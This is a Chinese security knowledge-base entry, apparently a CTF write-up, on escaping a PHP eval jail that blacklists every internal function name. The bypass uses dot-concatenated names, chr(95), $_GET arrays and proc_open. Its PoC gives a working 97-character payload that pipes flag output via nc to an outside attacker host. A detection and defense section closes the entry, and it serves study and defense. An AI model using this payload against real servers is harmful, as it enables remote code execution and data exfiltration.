---
id: web-php-rce-eval-jail-internal-function-blacklist-get-array-proc-open
title: 内置函数名全黑名单 + 长度受限的 eval jail 绕过：点拼接函数名、chr(95) 造下划线、$_GET 数组承载 proc_open 参数
type: scenario
domain: web
path: web/php/rce
technique: php-eval-jail-internal-function-blacklist-superglobal-proc-open
tags:
- php
- rce
- eval
- blacklist-bypass
- disable-functions
- proc-open
- variable-function
- superglobal
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1262
  verified_at: '2026-12-14T17:25:40+08:00'
  notes: 已对照原文与图01-08核对：get_defined_functions()['internal'] 全内置函数名黑名单（preg_match 逐个匹配）、字符黑名单、100 字符限制三题同 payload；点拼接 phpinfo/chr/proc_open、chr(95) 构造下划线（_ 为 gettext 内置函数故被拦）、$$_GET + current/next 承载 proc_open 参数、thisfile=/var/ 目录绕过，均与原文一致；最终 97 字符 payload 与 disable_functions 未禁 proc_open 的结论一致。未验证点：未在本环境复现；PHP 5.6.40 为题目环境，未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-eval-jail-internal-function-blacklist-get-array-proc-open/
draft: false
kb_aliases:
- 内置函数名黑名单绕过
- get_defined_functions 黑名单
- 点拼接函数名
- chr(95) 构造下划线
- $_GET 传参数数组
- proc_open 绕过 disable_functions
- 长度受限 eval payload
---

## 一句话结论

当 eval 前的 `check()` 用 `get_defined_functions()['internal']` 把全部内置函数名逐一对输入做 `preg_match`、再叠加字符黑名单与 100 字符长度限制时，可以用点号拼接函数名（`p.h.p.i.n.f.o`、`ch.r`、`pr.oc.$u.op.en`）避开字面匹配、用 `chr(95)` 构造下划线、用 `$$_GET` 加 `current`/`next` 从 GET 数组取命令与描述符数组，最终调用未被 `disable_functions` 禁用的 `proc_open` 执行命令，把 payload 压到 97 字符内。

## 原理

- **黑名单模型**：`foreach (get_defined_functions()['internal'] as $blacklisted) { if (preg_match('/'.$blacklisted.'/im', $input)) ... }` 把每个内置函数名当作正则去匹配输入；输入里出现 `phpinfo`、`proc_open`、`chr` 等字面串即被拦。随后还有字符黑名单（引号、方括号、反斜杠、`*`、反引号、`-`、`+`、`~`、花括号等）。
- **点号拼接绕过函数名匹配**：PHP 的 `.` 拼接可把标识符拆开——`$a=p.h.p.i.n.f.o;$a();` 输入中不含 `phpinfo` 字面量；未定义常量在 PHP 5/7 中按同名裸字符串处理（伴随 Notice），拼接结果为函数名。同理 `$b=ch.r;` 得 `chr`，`$e=pr.oc.$u.op.en;` 得 `proc_open`。
- **下划线也要构造**：`gettext` 扩展会注册一个名为 `_` 的内置函数，因此 `_` 本身在黑名单里，输入中出现任何下划线（包括 `proc_open`、`_GET` 中的）都会触发拦截；用 `$b=ch.r;$u=$b(95);` 得到 `_`，再用 `$u.G.E.T` 拼出 `_GET`、`$u.op.en` 拼出 `open`。
- **超全局变量承载参数**：`$k=$u.G.E.T;$g=$$k;` 即 `$g=$_GET`（可变变量）。`proc_open` 需要（命令、描述符数组、可选工作目录）三个参数，直接写数组会超出长度限制；把命令放在第一个 GET 参数、把描述符数组用 `arr[0][]=pipe&arr[0][]=r...` 放在第二个 GET 参数，再 `$c=cur.rent;$n=ne.xt;`（`current`/`next`）从 `$_GET` 依次取值，payload 内完全不需要写数组字面量。
- **proc_open 不在 disable_functions 中**：目标禁用 `exec/system/shell_exec/popen/passthru` 与大量文件函数，但漏掉 `proc_open`；它同样能起子进程执行命令，是 `disable_functions` 绕过的常见缺口。
- **前置 thisfile 检查**：`is_file($thisfille)` 为真则拒绝、`file_exists` 为假则拒绝；传一个目录（如 `/var/`）即可同时满足"不是文件、存在"。

## 触发条件

- 存在 `eval($userInput)`，前面是"全部内置函数名 + 字符"黑名单，`disable_functions` 禁用了常见命令执行函数但未禁 `proc_open`；
- `.`、`$`、`(`、`)`、`,`、`;` 等语法字符未被过滤，且 PHP 5/7 环境（未定义常量按字符串处理）；
- 输入长度受限（如 <100 字符），需要把参数放到超全局变量中承载；
- `thisfile` 等前置检查可用目录绕过。

## 利用步骤

1. 先用拼接 payload 执行 `phpinfo()`（`$a=p.h.p.i.n.f.o;$a();`），从 `disable_functions` 确认 `proc_open` 未被禁用。
2. 构造 `_`：`$b=ch.r;$u=$b(95);`；构造 `_GET`：`$k=$u.G.E.T;$g=$$k;`。
3. 构造 `current`/`next`：`$c=cur.rent;$n=ne.xt;`；构造 `proc_open`：`$e=pr.oc.$u.op.en;`。
4. 调用 `$e($c($g),$n($g),$j);`，即 `proc_open(current($_GET), next($_GET), $j)`。
5. 按顺序构造 GET 参数：第一个参数是命令，第二个是描述符数组，再放 `input` 与 `thisfile=/var/`；命令里可反向连接外带或直接读 flag。

## PoC

```text
http://<target>/?p=/readFlag /flag | nc <your-ip> <port>&arr[0][]=pipe&arr[0][]=r&arr[1][]=pipe&arr[1][]=w&arr[2][]=pipe&arr[2][]=w&input=$b=ch.r;$u=$b(95);$k=$u.G.E.T;$c=cur.rent;$n=ne.xt;$g=$$k;$e=pr.oc.$u.op.en;$e($c($g),$n($g),$j);&thisfile=/var/
```

```php
// input 参数解码后等价于：
$b = 'ch'.'r';
$u = $b(95);                 // '_'
$k = $u.'G'.'E'.'T';         // '_GET'
$c = 'cur'.'rent';           // current
$n = 'ne'.'xt';              // next
$g = $$k;                    // $_GET
$e = 'pr'.'oc'.$u.'op'.$u.'en';  // proc_open
$e($c($g), $n($g), $j);      // proc_open(current($_GET), next($_GET), $j)
```

说明：原文在 PHP 5.6.40 环境实测 97 字符 payload 一穿三；命令参数顺序必须保证 `current($_GET)` 取到命令、`next($_GET)` 取到描述符数组。

## 变体与关联

- 变体：`proc_open` 被禁时换 `pcntl_exec`、`imap_open`、`error_log`、`mail` 等未禁函数，或改走文件读取原语读 flag；`chr(95)` 可换 `hex2bin('5f')`、`dechex` 等构造。
- 变体：长度限制不严时可直接写 `proc_open('cmd', array(array('pipe','r')), $p)`；`$_GET` 数组技巧主要用于压缩 payload。
- 关联：[[web-php-rce-chr-concat-variable-function-blacklist-bypass]]（chr 拼接函数名变量调用的通用版）、[[web-php-rce-eval-char-blacklist-base-convert-chr-construction]]（base_convert 构造函数名）、[[web-php-rce-eval-jail-char-blacklist-file-read-primitives]]（同族 jail 的文件读取原语）、[[web-generic-command-injection-api-shell-semantics]]（proc_open 走 `sh -c` 的命令语义）。
- 边界：PHP 8 下未定义常量抛 Error，裸词拼接失效；`proc_open` 被禁用；黑名单同时拦截 `.`、`$`、括号或数字；`open_basedir` 限制目标路径时需换读法。

## 检测与防御

- 检测：eval 参数中出现点号拆分的裸词拼接（`p.h.p.i.n.f.o`、`pr.oc`）、`ch.r(`、`$$` 可变变量、`cur.rent`/`ne.xt`、GET 数组参数 `arr[0][]=pipe` 等特征；`proc_open` 子进程与异常外连。
- 防御：不要用 eval 执行用户输入；黑名单不是安全边界（内置函数名/字符都可用运行时拼接绕过）；`disable_functions` 必须覆盖 `proc_open`/`pcntl_exec` 等全部进程函数；限制 `display_errors`、`open_basedir`，并对动态函数调用做 RASP 拦截。
